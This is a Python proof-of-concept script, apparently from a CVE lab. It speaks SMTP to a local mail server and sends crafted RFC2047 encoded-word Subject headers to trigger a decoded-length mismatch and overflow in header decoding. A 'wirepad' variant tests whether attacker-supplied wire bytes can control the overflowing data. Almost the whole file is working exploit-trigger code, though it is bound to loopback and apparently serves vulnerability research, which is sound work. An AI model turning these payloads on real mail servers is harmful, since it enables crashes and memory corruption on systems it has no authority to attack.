#!/usr/bin/env python3
"""Loopback-only RFC2047 header-expansion trigger for CVE-2026-137702 lab.

Usage: python3 rfc2047_trigger.py PORT VARIANT [N]

Variants:
  plain    - ordinary Subject header (safe control)
  b64      - Subject: =?UTF-8?B?<base64 of 'hello'>?= (valid encoded word)
  err      - Subject: =?<src>?B?<b64>?= with a charset that makes iconv fail;
             N controls repeated encoded-word count (default 1)
  expanderr - UTF-16LE source, N ASCII chars plus a lone high surrogate,
              target charset UTF-32LE (config headers_charset); iconv emits
              expanded output then errors, so find_header keeps the raw
              buffer but reports the decoded length
  wirepad  - expanderr Subject plus a 50000-byte X-Pad header of chosen
             bytes; used with configure.wirepad.4.100.1 to test whether the
             overflow suffix can be sourced from the wire
"""
import base64
import socket
import sys

PORT = int(sys.argv[1])
VARIANT = sys.argv[2] if len(sys.argv) > 2 else "plain"
N = int(sys.argv[3]) if len(sys.argv) > 3 else 1


def read_reply(s):
    data = b""
    s.settimeout(10)
    while True:
        line = s.recv(4096)
        if not line:
            break
        data += line
        if data.endswith(b"\r\n") and b" " in data.split(b"\r\n")[-2][:4]:
            break
    return data


def cmd(s, c):
    s.sendall(c + b"\r\n")
    r = read_reply(s)
    print("C:", c.decode(errors="replace"))
    print("S:", r[:300])
    return r


def header(variant, n):
    if variant == "plain":
        return b"Subject: plain header\r\n"
    if variant == "b64":
        enc = base64.b64encode(b"hello").decode()
        return ("Subject: =?UTF-8?B?%s?=\r\n" % enc).encode()
    if variant == "err":
        # ISO-8859-1 source bytes translated to the configured charset;
        # an unsupported source charset makes iconv_open fail, which sets
        # the decoder's error while still returning decoded data.
        enc = base64.b64encode(b"ABC").decode()
        return ("Subject: " + "=?x-bogus-charset?B?%s?= " % enc * n).encode() + b"\r\n"
    if variant == "expanderr":
        payload = b"A\x00" * n + b"\x00\xd8"
        enc = base64.b64encode(payload).decode()
        return ("Subject: =?UTF-16LE?B?%s?=\r\n" % enc).encode()
    if variant == "wordchain":
        # Many RFC-2047-legal short words; each decodes one UTF-8 char then
        # hits a lone surrogate, so decoded length exceeds raw by one per word.
        word = "=?UTF-16LE?B?%s?=" % base64.b64encode(b"A\x00\x00\xd8").decode()
        return ("Subject: " + (word + " ") * n).encode() + b"\r\n"
    if variant == "badutf":
        enc = base64.b64encode(b"\xff\xfe\x80").decode()
        return ("Subject: =?UTF-8?B?%s?=\r\n" % enc).encode() + b"\r\n"
    if variant == "wirepad":
        return header("expanderr", n)
    raise SystemExit("unknown variant " + variant)


def main():
    s = socket.create_connection(("127.0.0.1", PORT), timeout=10)
    print("banner:", read_reply(s)[:200])
    cmd(s, b"EHLO trigger.local")
    cmd(s, b"MAIL FROM:<a@localhost>")
    cmd(s, b"RCPT TO:<a@localhost>")
    cmd(s, b"DATA")
    wire = b""
    if VARIANT == "wirepad":
        wire = b"X-Pad: " + (b"E2S-WIRE-PAD!" * 4000)[:50000] + b"\r\n"
    s.sendall(b"A: 1\r\n" + header(VARIANT, N) + wire + b"\r\nbody\r\n.\r\n")
    try:
        print("data reply:", s.recv(4096)[:300])
    except Exception as e:
        print("data recv:", repr(e))
    s.close()


if __name__ == "__main__":
    main()
